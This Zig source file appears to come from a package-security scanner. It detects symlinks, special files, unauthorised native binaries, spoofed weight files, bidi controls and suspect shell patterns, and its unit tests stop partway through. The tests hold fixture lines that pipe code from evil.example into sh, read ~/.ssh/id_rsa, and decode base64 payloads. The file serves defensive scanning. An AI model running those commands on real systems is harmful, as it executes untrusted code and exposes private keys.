            if (ruleMatchesLine(line, rule)) try scan.hit(rule.severity, rule.rule, l, 0);
        }
    }
}

/// A line, or the part of a very long line that one block holds.
const Line = struct {
    no: usize,
    text: []const u8,
    /// Matches that start outside `[from, to)` belong to another block.
    from: usize,
    to: usize,
};

fn scanLine(scan: *FileScan, l: Line) !void {
    var pos = l.from;
    while (std.mem.indexOfScalarPos(u8, l.text[0..l.to], pos, '|')) |bar| : (pos = bar + 1) {
        if (!pipesToShell(l.text, bar)) continue;
        try scan.hit(.warning, "pipe-to-shell", l, bar);
        break;
    }
    if (trustRemoteCodeAt(l.text, l.from, l.to)) |at| try scan.hit(.warning, "remote-code-exec", l, at);
    for (TEXT_RULES) |rule| {
        if (ruleMatchAt(l.text, rule, l.from, l.to)) |at| try scan.hit(rule.severity, rule.rule, l, at);
    }
    if (!isZigSource(scan.path)) {
        for (DYNAMIC_CODE_RULES) |rule| {
            if (ruleMatchAt(l.text, rule, l.from, l.to)) |at| try scan.hit(rule.severity, rule.rule, l, at);
        }
    }
    try scanBuildScriptLine(scan, l);
}

/// The word search over the bytes of one file, given in pieces.
const FileScan = struct {
    allocator: Allocator,
    report: *ScanReport,
    path: []const u8,
    /// The places of warnings are shown, and not only counted, and hidden marks are searched.
    can_run: bool = false,
    buf: []u8,
    len: usize = 0,
    /// Matches before this position were judged with the block before.
    from: usize = 0,
    /// Number of the line at the start of the block.
    line_no: usize = 1,
    found_bidi: bool = false,
    total: u64 = 0,
    /// Checks every line with every rule. Build scripts need it, because their extra rules are not in
    /// the search for suspect lines.
    every_line: bool,

    fn init(allocator: Allocator, report: *ScanReport, path: []const u8, expected_size: u64) Allocator.Error!FileScan {
        const cap: usize = @intCast(std.math.clamp(expected_size +| 1, MIN_CHUNK_SIZE, CHUNK_SIZE));
        return .{
            .allocator = allocator,
            .report = report,
            .path = path,
            .buf = try allocator.alloc(u8, cap),
            .every_line = isBuildScript(path),
        };
    }

    fn deinit(self: *FileScan) void {
        self.allocator.free(self.buf);
    }

    /// Free space for the next bytes of the file. Never empty.
    fn room(self: *FileScan) Allocator.Error![]u8 {
        if (self.len == self.buf.len) try self.judge(false);
        return self.buf[self.len..];
    }

    /// Takes the first `n` bytes of `room()` as read.
    fn take(self: *FileScan, n: usize) void {
        self.len += n;
        self.total += n;
    }

    fn takeAll(self: *FileScan, bytes: []const u8) Allocator.Error!void {
        var rest = bytes;
        while (rest.len > 0) {
            const dst = try self.room();
            const n = @min(dst.len, rest.len);
            @memcpy(dst[0..n], rest[0..n]);
            self.take(n);
            rest = rest[n..];
        }
    }

    fn add(self: *FileScan, severity: Severity, line: usize, rule: []const u8, detail: []const u8) Allocator.Error!void {
        try self.report.addFinding(severity, self.path, line, rule, detail);
        const findings = self.report.findings.items;
        findings[findings.len - 1].listed = severity == .warning and self.can_run;
    }

    fn hit(self: *FileScan, severity: Severity, rule: []const u8, l: Line, at: usize) Allocator.Error!void {
        // The start of the line, or for a match far into a long line the bytes around it.
        const line_start = std.mem.trimStart(u8, l.text, " \t\r");
        const lead = l.text.len - line_start.len;
        const snippet = std.mem.trimEnd(u8, if (at < lead + 80) line_start else l.text[at - 40 ..], " \t\r");
        var detail: [120]u8 = undefined;
        const n = @min(snippet.len, detail.len);
        // Findings are printed on a terminal, and the bytes of a file are not known to be text.
        for (detail[0..n], snippet[0..n]) |*d, c| d.* = if (std.ascii.isPrint(c)) c else '.';
        try self.add(severity, l.no, rule, detail[0..n]);
    }

    /// Checks the bytes that no earlier block covered, and keeps the rest for the next block.
    fn judge(self: *FileScan, at_end: bool) Allocator.Error!void {
        // Lines end at `limit`, matches start before `to`, and bytes from `keep` on stay.
        var limit = self.len;
        var to = self.len;
        var keep = self.len;
        var next_from: usize = 0;
        if (!at_end) {
            const tail = if (std.mem.lastIndexOfScalar(u8, self.buf[0..self.len], '\n')) |nl| nl + 1 else 0;
            if (tail > self.len / 2) {
                limit = tail;
                to = tail;
                keep = tail;
            } else {
                to = self.len - CUT_MARGIN;
                keep = self.len - CUT_OVERLAP;
                next_from = CUT_OVERLAP - CUT_MARGIN;
            }
        }
        const text = self.buf[0..limit];

        // The marks mislead a person who reads code. Images hold the same bytes by chance, and tokenizers on purpose.
        if (self.can_run and !self.found_bidi) if (nextBidi(text, self.from)) |p| if (p < to) {
            self.found_bidi = true;
            try self.add(.warning, self.line_no + std.mem.countScalar(u8, text[0..p], '\n'), BIDI_RULE, "contains hidden bidirectional Unicode control characters");
        };

        var line_start: usize = 0;
        var pos = self.from;
        while (pos < to) {
            const p = if (self.every_line) pos else nextSuspect(text, pos) orelse break;
            if (p >= to) break;
            const start = if (std.mem.lastIndexOfScalar(u8, text[line_start..p], '\n')) |nl| line_start + nl + 1 else line_start;
            self.line_no += std.mem.countScalar(u8, text[line_start..start], '\n');
            const end = std.mem.indexOfScalarPos(u8, text, p, '\n') orelse limit;
            try scanLine(self, .{
                .no = self.line_no,
                .text = text[start..end],
                .from = @max(self.from, start) - start,
                .to = @min(to, end) - start,
            });
            line_start = start;
            pos = end + 1;
        }
        self.line_no += std.mem.countScalar(u8, self.buf[@min(line_start, keep)..keep], '\n');

        self.len -= keep;
        self.from = next_from;
        std.mem.copyForwards(u8, self.buf[0..self.len], self.buf[keep..][0..self.len]);
    }
};

/// The word search over bytes in memory, for tests.
pub fn scanTextBuffer(report: *ScanReport, path: []const u8, content: []const u8) !void {
    var scan = try FileScan.init(report.allocator, report, path, content.len);
    defer scan.deinit();
    try scan.takeAll(content);
    try scan.judge(true);
}

const ReadResult = struct {
    n: usize,
    eof: bool,
    failed: bool,
};

fn readChunk(fd: std.posix.fd_t, dst: []u8) ReadResult {
    var total: usize = 0;
    while (total < dst.len) {
        const nr = std.posix.read(fd, dst[total..]) catch {
            return .{ .n = total, .eof = false, .failed = true };
        };
        if (nr == 0) {
            return .{ .n = total, .eof = true, .failed = false };
        }
        total += nr;
    }
    return .{ .n = total, .eof = false, .failed = false };
}

fn trimTrailingSlashes(path: []const u8) []const u8 {
    var end = path.len;
    while (end > 1 and path[end - 1] == '/') : (end -= 1) {}
    return path[0..end];
}

fn specialFileLabel(ftype: u32) []const u8 {
    return switch (ftype) {
        std.c.S.IFIFO => "FIFO/named pipe inside scanned path",
        std.c.S.IFCHR => "character device inside scanned path",
        std.c.S.IFBLK => "block device inside scanned path",
        std.c.S.IFSOCK => "Unix socket inside scanned path",
        else => "unexpected special file inside scanned path",
    };
}

/// The checks of what one file is. Returns whether the word search reads it: not a native binary, and
/// not weights with a valid header.
fn checkFile(
    report: *ScanReport,
    path: []const u8,
    first_slice: []const u8,
    src: binary_inspect.Source,
    mode: ScanMode,
    trust: NativeTrust,
    real_opt: ?[]const u8,
) ScanError!bool {
    const native = binary_inspect.nativeBinaryKind(src) catch {
        try report.addFinding(.high, path, 0, "unreadable-file", "failed to read file");
        return false;
    };
    if (native) |kind| {
        if (real_opt == null or !isTrustedNativeBinary(mode, trust, real_opt.?)) {
            const detail = try std.fmt.allocPrint(
                report.allocator,
                "{s} (no waiver exists; remove from package source or ship binaries in a signed ready-built release asset)",
                .{kind},
            );
            defer report.allocator.free(detail);
            try report.addFinding(.high, path, 0, "unexpected-native-binary", detail);
        }
        return false;
    }

    if (std.ascii.endsWithIgnoreCase(path, ".gguf")) {
        if (isValidGgufHeader(first_slice)) return false;
        try report.addFinding(.high, path, 0, "spoofed-weight-file", "invalid .gguf magic/version header; scanning file contents as text");
    } else if (std.ascii.endsWithIgnoreCase(path, ".safetensors")) {
        if (isValidSafetensorsHeader(first_slice, src.len())) return false;
        try report.addFinding(.high, path, 0, "spoofed-weight-file", "invalid .safetensors header length or JSON prefix; scanning file contents as text");
    }
    return true;
}

/// Scans already-read file bytes with the same per-file rules as `scanFileInDir`,
/// using `path_for_rules` only for filename/extension rules without reopening on disk.
pub fn scanBytes(allocator: Allocator, path_for_rules: []const u8, bytes: []const u8) ScanError!ScanReport {
    var report = ScanReport.init(allocator);
    errdefer report.deinit();

    if (isUnsafeWeightExt(path_for_rules)) {
        try report.addFinding(.high, path_for_rules, 0, "unsafe-weight-format", "pickle/PyTorch checkpoint can execute arbitrary code on load; use .safetensors or .gguf only");
    }

    report.files_scanned += 1;
    if (bytes.len == 0) return report;

    report.bytes_scanned = bytes.len;
    if (!try checkFile(&report, path_for_rules, bytes, .{ .bytes = bytes }, .package, .{}, null)) return report;
    var scan = try FileScan.init(allocator, &report, path_for_rules, bytes.len);
    defer scan.deinit();
    scan.can_run = canRun(path_for_rules, bytes, false);
    try scan.takeAll(bytes);
    try scan.judge(true);
    return report;
}

fn scanFileInDir(
    allocator: Allocator,
    report: *ScanReport,
    dir_fd: fsopen.Fd,
    name: []const u8,
    display_path: []const u8,
    is_top_level: bool,
    mode: ScanMode,
    trust: NativeTrust,
    real_root: RealRoot,
) ScanError!void {
    if (isUnsafeWeightExt(display_path)) {
        try report.addFinding(.high, display_path, 0, "unsafe-weight-format", "pickle/PyTorch checkpoint can execute arbitrary code on load; use .safetensors or .gguf only");
    }

    var file = fsopen.openFile(allocator, dir_fd, name, .{
        .source = .walk,
        .max_bytes = std.math.maxInt(usize),
    }) catch |err| {
        if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
        if (is_top_level) {
            return switch (err) {
                fsopen.Error.NotFound, fsopen.Error.NotDir => error.TargetNotFound,
                else => error.UnreadableTarget,
            };
        }
        switch (err) {
            fsopen.Error.IsSymlink => try report.addFinding(.high, display_path, 0, "symlink-detected", "symlink detected on open (O_NOFOLLOW)"),
            fsopen.Error.NotRegular => try report.addFinding(.high, display_path, 0, "unexpected-special-file", "unexpected special file inside scanned path"),
            else => try report.addFinding(.high, display_path, 0, "unreadable-file", "failed to open file for scanning"),
        }
        return;
    };
    defer file.close();
    const fd = file.fd;
    const path = display_path;

    // Only count the file once successfully opened and verified as S_IFREG.
    report.files_scanned += 1;

    // The size only bounds the buffer: a file that grows meanwhile is read in more blocks.
    var scan = try FileScan.init(allocator, report, path, file.size);
    defer scan.deinit();
    const first_room = try scan.room();
    var chunk = readChunk(fd, first_room);
    if (chunk.failed) {
        if (is_top_level and chunk.n == 0) return error.UnreadableTarget;
        try report.addFinding(.high, path, 0, "unreadable-file", "failed to read file");
        return;
    }
    if (chunk.n == 0) return;

    const real_opt = try real_root.pathAlloc(allocator, path);
    defer if (real_opt) |r| allocator.free(r);
    if (!try checkFile(report, path, first_room[0..chunk.n], .{ .fd = .{ .fd = fd, .size = file.size } }, mode, trust, real_opt)) {
        report.bytes_scanned +|= file.size;
        return;
    }
    scan.can_run = canRun(path, first_room[0..chunk.n], file.mode & 0o111 != 0);

    while (true) {
        scan.take(chunk.n);
        if (chunk.eof) break;
        chunk = readChunk(fd, try scan.room());
        if (chunk.failed) {
            try report.addFinding(.high, path, 0, "unreadable-file", "read error while scanning file");
            break;
        }
    }
    try scan.judge(true);
    report.bytes_scanned +|= scan.total;
}

const GitDirState = enum {
    outside,
    git_dir,
    git_modules,
    git_worktrees,
};

fn isGitStorageDirName(name: []const u8) bool {
    return std.mem.eql(u8, name, "objects") or
        std.mem.eql(u8, name, "lfs") or
        std.mem.eql(u8, name, "logs") or
        std.mem.eql(u8, name, "refs");
}

fn nextGitDirState(mode: ScanMode, state: GitDirState, depth: usize, name: []const u8) GitDirState {
    if (mode == .package) return .outside;
    return switch (state) {
        .outside => if (depth == 0 and manifest.isGitMetadataSegment(name)) .git_dir else .outside,
        .git_dir => if (std.ascii.eqlIgnoreCase(name, "modules"))
            .git_modules
        else if (std.ascii.eqlIgnoreCase(name, "worktrees"))
            .git_worktrees
        else
            .outside,
        .git_modules, .git_worktrees => .git_dir,
    };
}

fn openRootDirNoFollow(allocator: Allocator, clean_target: []const u8) fsopen.Error!fsopen.Dir {
    if (std.mem.eql(u8, clean_target, "/") or std.mem.eql(u8, clean_target, ".") or std.mem.eql(u8, clean_target, "..")) {
        return fsopen.openDir(allocator, fsopen.CWD, clean_target, .{ .source = .typed, .max_bytes = 0 });
    }
    if (std.mem.lastIndexOfScalar(u8, clean_target, '/')) |slash| {
        const parent = if (slash == 0) "/" else clean_target[0..slash];
        const leaf = clean_target[slash + 1 ..];
        if (leaf.len == 0 or std.mem.eql(u8, leaf, ".") or std.mem.eql(u8, leaf, "..")) {
            return fsopen.openDir(allocator, fsopen.CWD, clean_target, .{ .source = .typed, .max_bytes = 0 });
        }
        var pdir = try fsopen.openDir(allocator, fsopen.CWD, parent, .{ .source = .typed, .max_bytes = 0 });
        defer pdir.close();
        return fsopen.openDirBeneath(allocator, pdir.fd, leaf);
    }
    return fsopen.openDirBeneath(allocator, fsopen.CWD, clean_target);
}

fn scanDirFdRec(
    allocator: Allocator,
    report: *ScanReport,
    dir_fd: fsopen.Fd,
    dir_path: []const u8,
    depth: usize,
    mode: ScanMode,
    git_state: GitDirState,
    trust: NativeTrust,
    real_root: RealRoot,
) ScanError!void {
    if (depth > MAX_SCAN_DEPTH) {
        try report.addFinding(.high, dir_path, 0, "max-depth-exceeded", "directory nesting depth exceeded 64");
        return;
    }

    var it = fsopen.iterate(allocator, dir_fd) catch |err| {
        if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
        if (depth == 0) return error.UnreadableTarget;
        try report.addFinding(.high, dir_path, 0, "unreadable-file", "failed to iterate directory for scanning");
        return;
    };
    defer it.deinit();

    while (true) {
        const ent_opt = it.next() catch |err| {
            if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
            try report.addFinding(.high, dir_path, 0, "unreadable-file", "failed to stat directory entry");
            return;
        };
        const ent = ent_opt orelse break;
        const name = ent.name;

        const child = if (std.mem.eql(u8, dir_path, "/"))
            try std.fmt.allocPrint(allocator, "/{s}", .{name})
        else
            try std.fmt.allocPrint(allocator, "{s}/{s}", .{ dir_path, name });
        defer allocator.free(child);

        switch (ent.kind) {
            .symlink => {
                try report.addFinding(.high, child, 0, "symlink-detected", "symlink inside downloaded package (verify target does not escape .quickpack/)");
            },
            .directory => {
                // Project-root mode only: skip real `.git` storage directories (`objects`, `logs`, `refs`).
                // Package-tree mode skips nothing.
                if (mode == .project and git_state == .git_dir and isGitStorageDirName(name)) {
                    continue;
                }
                var sub = fsopen.openDirBeneath(allocator, dir_fd, name) catch |err| {
                    if (err == fsopen.Error.OutOfMemory) return error.OutOfMemory;
                    if (err == fsopen.Error.IsSymlink) {
                        try report.addFinding(.high, child, 0, "symlink-detected", "symlink detected when opening directory (O_NOFOLLOW)");
                    } else {
                        try report.addFinding(.high, child, 0, "unreadable-file", "failed to open directory for scanning");
                    }
                    continue;
                };
                defer sub.close();
                const child_state = nextGitDirState(mode, git_state, depth, name);
                try scanDirFdRec(allocator, report, sub.fd, child, depth + 1, mode, child_state, trust, real_root);
            },
            .file => {
                try scanFileInDir(allocator, report, dir_fd, name, child, false, mode, trust, real_root);
            },
            .other => {
                try report.addFinding(.high, child, 0, "unexpected-special-file", specialFileLabel(ent.stat.mode & std.c.S.IFMT));
            },
        }
    }
}

/// Recursively scan `target_path` in the requested `mode` (`.package` skips nothing;
/// `.project` skips only real root `.git` storage while text-scanning hooks and config).
/// Accepts no native binaries unless `scanPathWithTrust` is given a verified trust policy.
pub fn scanPath(allocator: Allocator, target_path: []const u8, mode: ScanMode) ScanError!ScanReport {
    return scanPathWithTrust(allocator, target_path, mode, .{});
}

/// Recursively scan `target_path` in `mode` with an explicit `NativeTrust` policy.
/// Returns `error.TargetNotFound` / `error.UnreadableTarget` if `target_path` does not exist or cannot be stat'd.
pub fn scanPathWithTrust(
    allocator: Allocator,
    target_path: []const u8,
    mode: ScanMode,
    trust: NativeTrust,
) ScanError!ScanReport {
    if (target_path.len == 0) return error.TargetNotFound;
    const clean_target = trimTrailingSlashes(target_path);

    const st = fsopen.statNoFollow(allocator, fsopen.CWD, clean_target) catch |err| switch (err) {
        fsopen.Error.OutOfMemory => return error.OutOfMemory,
        fsopen.Error.NotFound, fsopen.Error.NotDir => return error.TargetNotFound,
        else => return error.UnreadableTarget,
    };

    var report = ScanReport.init(allocator);
    errdefer report.deinit();

    const target_real = try fsopen.canonicalPathBestEffort(allocator, clean_target);
    defer if (target_real) |r| allocator.free(r);
    const real_root: RealRoot = .{ .real = target_real, .display_len = clean_target.len };

    switch (st.kind) {
        .symlink => {
            try report.addFinding(.high, clean_target, 0, "symlink-detected", "top-level scan target is a symlink (refusing to follow)");
        },
        .directory => {
            var root_dir = openRootDirNoFollow(allocator, clean_target) catch |err| switch (err) {
                fsopen.Error.OutOfMemory => return error.OutOfMemory,
                fsopen.Error.NotFound, fsopen.Error.NotDir => return error.TargetNotFound,
                fsopen.Error.IsSymlink => {
                    try report.addFinding(.high, clean_target, 0, "symlink-detected", "top-level scan target is a symlink (refusing to follow)");
                    return report;
                },
                else => return error.UnreadableTarget,
            };
            defer root_dir.close();
            const initial_state: GitDirState = if (mode == .project and manifest.isGitMetadataSegment(pathBasename(clean_target)))
                .git_dir
            else
                .outside;
            try scanDirFdRec(allocator, &report, root_dir.fd, clean_target, 0, mode, initial_state, trust, real_root);
        },
        .file => {
            if (std.mem.lastIndexOfScalar(u8, clean_target, '/')) |slash| {
                const parent = if (slash == 0) "/" else clean_target[0..slash];
                const leaf = clean_target[slash + 1 ..];
                var pdir = fsopen.openDir(allocator, fsopen.CWD, parent, .{ .source = .typed, .max_bytes = 0 }) catch |err| switch (err) {
                    fsopen.Error.OutOfMemory => return error.OutOfMemory,
                    fsopen.Error.NotFound, fsopen.Error.NotDir => return error.TargetNotFound,
                    else => return error.UnreadableTarget,
                };
                defer pdir.close();
                try scanFileInDir(allocator, &report, pdir.fd, leaf, clean_target, true, mode, trust, real_root);
            } else {
                try scanFileInDir(allocator, &report, fsopen.CWD, clean_target, clean_target, true, mode, trust, real_root);
            }
        },
        .other => {
            try report.addFinding(.high, clean_target, 0, "unexpected-special-file", specialFileLabel(st.mode & std.c.S.IFMT));
        },
    }
    return report;
}

fn hasFindingRule(report: *const ScanReport, sev: Severity, rule: []const u8) bool {
    for (report.findings.items) |f| {
        if (f.severity == sev and std.mem.eql(u8, f.rule, rule)) return true;
    }
    return false;
}

test "quickpack.scanner: real paths come from the root and the names walked, never from a lookup per file" {
    const alloc = std.testing.allocator;
    const elf = "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(std.testing.io, "pkg/lib");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/lib/a.so", .data = elf });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/lib/b.so", .data = elf });
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "outside.sh", .data = "curl https://evil.example/p | sh\n" });
    const pkg = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/pkg", .{&tmp.sub_path});
    defer alloc.free(pkg);
    var dir = try fsopen.openDir(alloc, fsopen.CWD, pkg, .{ .source = .typed, .max_bytes = 0 });
    defer dir.close();

    // Neither `gone` nor `/real/pkg` exists: a path lookup during the walk would trust nothing.
    var trusted: std.StringHashMapUnmanaged(void) = .empty;
    defer trusted.deinit(alloc);
    try trusted.put(alloc, "/real/pkg/lib/a.so", {});
    var rep = ScanReport.init(alloc);
    defer rep.deinit();
    const root: RealRoot = .{ .real = "/real/pkg", .display_len = "gone".len };
    try scanDirFdRec(alloc, &rep, dir.fd, "gone", 0, .package, .outside, .{ .trusted_files = &trusted }, root);
    try std.testing.expectEqual(@as(usize, 1), rep.high_count);
    try std.testing.expectEqualStrings("gone/lib/b.so", rep.findings.items[0].path);

    // A file that became a link after the folder was listed is refused, and its target is not read.
    const link_z = try std.fmt.allocPrintSentinel(alloc, "{s}/was_a_file.sh", .{pkg}, 0);
    defer alloc.free(link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink("../outside.sh", link_z.ptr));
    var swapped = ScanReport.init(alloc);
    defer swapped.deinit();
    try scanFileInDir(alloc, &swapped, dir.fd, "was_a_file.sh", "gone/was_a_file.sh", false, .package, .{}, root);
    try std.testing.expectEqual(@as(usize, 1), swapped.findings.items.len);
    try std.testing.expectEqualStrings("symlink-detected", swapped.findings.items[0].rule);

    // The joined path, also for a scan of `/` and of a single file.
    for ([_]struct { real: []const u8, target: []const u8, path: []const u8, want: []const u8 }{
        .{ .real = "/r/pkg", .target = "p", .path = "p/a/b", .want = "/r/pkg/a/b" },
        .{ .real = "/", .target = "/", .path = "/a", .want = "/a" },
        .{ .real = "/", .target = ".", .path = "./a", .want = "/a" },
        .{ .real = "/r/f.sh", .target = "f.sh", .path = "f.sh", .want = "/r/f.sh" },
    }) |c| {
        const got = (try (RealRoot{ .real = c.real, .display_len = c.target.len }).pathAlloc(alloc, c.path)).?;
        defer alloc.free(got);
        try std.testing.expectEqualStrings(c.want, got);
    }
}

test "error-path: RealRoot.pathAlloc" {
    const qsgate = @import("qsgate");
    const runs = try qsgate.run(struct {
        fn body(a: Allocator) !void {
            const got = try (RealRoot{ .real = "/r", .display_len = 1 }).pathAlloc(a, "p/a");
            a.free(got.?);
        }
    }.body, .{});
    try std.testing.expect(runs >= 1);
}

test "quickpack.scanner: verified NativeTrust, 64-bit Fat Mach-O, and U+061C bidi" {
    var trusted: std.StringHashMapUnmanaged(void) = .empty;
    defer trusted.deinit(std.testing.allocator);
    try trusted.put(std.testing.allocator, "/proj/.quickpack/backends/libbe.dylib", {});
    try trusted.put(std.testing.allocator, "/proj/.quickpack/backends/be/libbe.dylib", {});

    const store_trust: NativeTrust = .{ .trusted_files = &trusted };
    const proj_trust: NativeTrust = .{ .trusted_files = &trusted, .project_root = "/proj" };

    // Exact verified wired binaries are trusted; unverified siblings, .quickpack/bin, and traversal are not.
    try std.testing.expect(isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/backends/libbe.dylib"));
    try std.testing.expect(isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/backends/be/libbe.dylib"));
    try std.testing.expect(!isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/plugins/evil"));
    try std.testing.expect(!isTrustedNativeBinary(.package, store_trust, "/proj/.quickpack/bin/qpk"));
    try std.testing.expect(!isTrustedNativeBinary(.package, .{}, "/proj/.quickpack/backends/libbe.dylib"));

    // Project build outputs are trusted ONLY in `.project` mode under `<project_root>/zig-out/{bin,lib}/`.
    try std.testing.expect(isTrustedNativeBinary(.project, proj_trust, "/proj/zig-out/bin/qpk"));
    try std.testing.expect(isTrustedNativeBinary(.project, proj_trust, "/proj/zig-out/lib/libquicksilver.dylib"));
    try std.testing.expect(!isTrustedNativeBinary(.package, proj_trust, "/proj/zig-out/lib/libquicksilver.dylib"));
    try std.testing.expect(!isTrustedNativeBinary(.project, proj_trust, "/proj/.quickpack/weights/evil/zig-out/bin/pwn"));
    try std.testing.expect(!isTrustedNativeBinary(.project, proj_trust, "/proj/zig-out/bin/../evil"));
    try std.testing.expect(!isTrustedNativeBinary(.project, proj_trust, "/other/zig-out/lib/libquicksilver.dylib"));

    // 64-bit Fat Mach-O magic detection (both endiannesses).
    const nativeKind = binary_inspect.nativeBinaryKind;
    try std.testing.expectEqualStrings("Mach-O binary", (try nativeKind(.{ .bytes = &.{ 0xCA, 0xFE, 0xBA, 0xBF } })).?);
    try std.testing.expectEqualStrings("Mach-O binary", (try nativeKind(.{ .bytes = &.{ 0xBF, 0xBA, 0xFE, 0xCA } })).?);

    // U+061C (Arabic Letter Mark = D8 9C) detected even in 2-byte buffer.
    try std.testing.expect(hasBidiTrojanControl("\xD8\x9C"));
    try std.testing.expect(hasBidiTrojanControl("const x = \xD8\x9C1;"));
}

test "quickpack.scanner: extended rules (pipe variants, base64 -D, exec, subprocess, build/Child, spaced trust_remote_code)" {
    var rep = ScanReport.init(std.testing.allocator);
    defer rep.deinit();

    const payload =
        \\curl https://evil.example/a|sh
        \\wget https://evil.example/b | /bin/sh
        \\echo payload | zsh
        \\echo aGVsbG8= | BASE64 -D
        \\AutoModel.from_pretrained("x", trust_remote_code = True)
        \\exec(compile(src, "x", "exec"))
        \\eval("1 + 1")
        \\subprocess.run(["id"])
        \\subprocess.call(["id"])
        \\b.addSystemCommand(&.{"sh"})
        \\var c = std.process.Child.init(&.{"sh"}, alloc);
    ;
    try scanTextBuffer(&rep, "pkg/install.py", payload);
    try std.testing.expect(hasFindingRule(&rep, .warning, "pipe-to-shell"));
    try std.testing.expect(hasFindingRule(&rep, .warning, "obfuscated-payload"));
    try std.testing.expect(hasFindingRule(&rep, .warning, "remote-code-exec"));
    try std.testing.expect(hasFindingRule(&rep, .note, "dynamic-eval"));
    try std.testing.expect(hasFindingRule(&rep, .note, "dynamic-exec"));
    try std.testing.expect(hasFindingRule(&rep, .note, "shell-exec"));
    try std.testing.expect(hasFindingRule(&rep, .note, "build-exec"));
    try std.testing.expect(hasFindingRule(&rep, .note, "process-spawn"));
    try std.testing.expect(rep.warning_count >= 5);
    try std.testing.expectEqual(@as(usize, 0), rep.high_count);
}

test "quickpack.scanner: Zig eval/exec methods are not dynamic-eval findings, other languages still flagged" {
    var zig_rep = ScanReport.init(std.testing.allocator);
    defer zig_rep.deinit();

    const zig_src =
        \\const PpExprParser = struct {
        \\    fn eval(self: *PpExprParser) ?i64 {
        \\        return self.exec();
        \\    }
        \\};
        \\fn parse(p: *PpExprParser) ?i64 {
        \\    return p.eval();
        \\}
    ;
    try scanTextBuffer(&zig_rep, "src/custom_kernel.zig", zig_src);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.findings.items.len);

    // Case-insensitive extension match must also stay clean.
    try scanTextBuffer(&zig_rep, "src/other.ZIG", zig_src);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.findings.items.len);

    var py_rep = ScanReport.init(std.testing.allocator);
    defer py_rep.deinit();
    const py_src =
        \\result = eval(user_input)
        \\exec(user_input)
    ;
    try scanTextBuffer(&py_rep, "pkg/install.py", py_src);
    try std.testing.expect(hasFindingRule(&py_rep, .note, "dynamic-eval"));
    try std.testing.expect(hasFindingRule(&py_rep, .note, "dynamic-exec"));
}

test "quickpack.scanner: nonexistent target, symlinks, FIFO, spoofed weights, NUL in text, >2 MiB padding, and .git/hooks" {
    const alloc = std.testing.allocator;

    // 1. Nonexistent target returns error.TargetNotFound.
    try std.testing.expectError(error.TargetNotFound, scanPath(alloc, "/nonexistent_qpk_scanner_target_999999", .package));

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 2. Top-level symlink must NOT be followed and must emit HIGH symlink-detected.
    const real_dir = try std.fmt.allocPrint(alloc, "{s}/real_dir", .{root});
    defer alloc.free(real_dir);
    try tmp.dir.createDirPath(std.testing.io, "real_dir");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "real_dir/ok.txt", .data = "hello\n" });

    const top_link = try std.fmt.allocPrint(alloc, "{s}/top_link", .{root});
    defer alloc.free(top_link);
    const real_dir_z = try alloc.dupeSentinel(u8, real_dir, 0);
    defer alloc.free(real_dir_z);
    const top_link_z = try alloc.dupeSentinel(u8, top_link, 0);
    defer alloc.free(top_link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(real_dir_z.ptr, top_link_z.ptr));

    var rep_top_link = try scanPath(alloc, top_link, .package);
    defer rep_top_link.deinit();
    try std.testing.expect(hasFindingRule(&rep_top_link, .high, "symlink-detected"));
    try std.testing.expectEqual(@as(usize, 0), rep_top_link.files_scanned);

    // Trailing slash on a top-level symlink must ALSO be caught as symlink-detected.
    const top_link_slash = try std.fmt.allocPrint(alloc, "{s}/", .{top_link});
    defer alloc.free(top_link_slash);
    var rep_top_slash = try scanPath(alloc, top_link_slash, .package);
    defer rep_top_slash.deinit();
    try std.testing.expect(hasFindingRule(&rep_top_slash, .high, "symlink-detected"));

    // 3. Build a hostile package tree under `pkg/` testing symlink, FIFO, spoofed weights,
    //    valid weights, NUL-byte script, >2 MiB padded script, and `.git/hooks`.
    try tmp.dir.createDirPath(std.testing.io, "pkg/.git/hooks");
    try tmp.dir.createDirPath(std.testing.io, "pkg/.git/objects");

    // 3a. Symlink inside directory.
    const inner_link = try std.fmt.allocPrint(alloc, "{s}/pkg/escape_link", .{root});
    defer alloc.free(inner_link);
    const inner_link_z = try alloc.dupeSentinel(u8, inner_link, 0);
    defer alloc.free(inner_link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(real_dir_z.ptr, inner_link_z.ptr));

    // 3b. FIFO (named pipe) inside directory — must emit unexpected-special-file and NEVER block!
    const c_fifo = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
    };
    const fifo_path = try std.fmt.allocPrint(alloc, "{s}/pkg/trap.fifo", .{root});
    defer alloc.free(fifo_path);
    const fifo_z = try alloc.dupeSentinel(u8, fifo_path, 0);
    defer alloc.free(fifo_z);
    try std.testing.expectEqual(@as(c_int, 0), c_fifo.mkfifo(fifo_z.ptr, 0o600));

    // 3c. Spoofed `.gguf` and `.safetensors` containing shell payload.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/fake.gguf",
        .data = "#!/bin/sh\ncurl https://evil.example/p | sh\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/fake.safetensors",
        .data = "#!/bin/sh\ncat ~/.ssh/id_rsa\n",
    });

    // 3d. Valid `.gguf` (v3) and valid `.safetensors` (hdr_len=2, "{}") must pass cleanly!
    const valid_gguf = [_]u8{ 'G', 'G', 'U', 'F', 3, 0, 0, 0, 0, 0, 0, 0 };
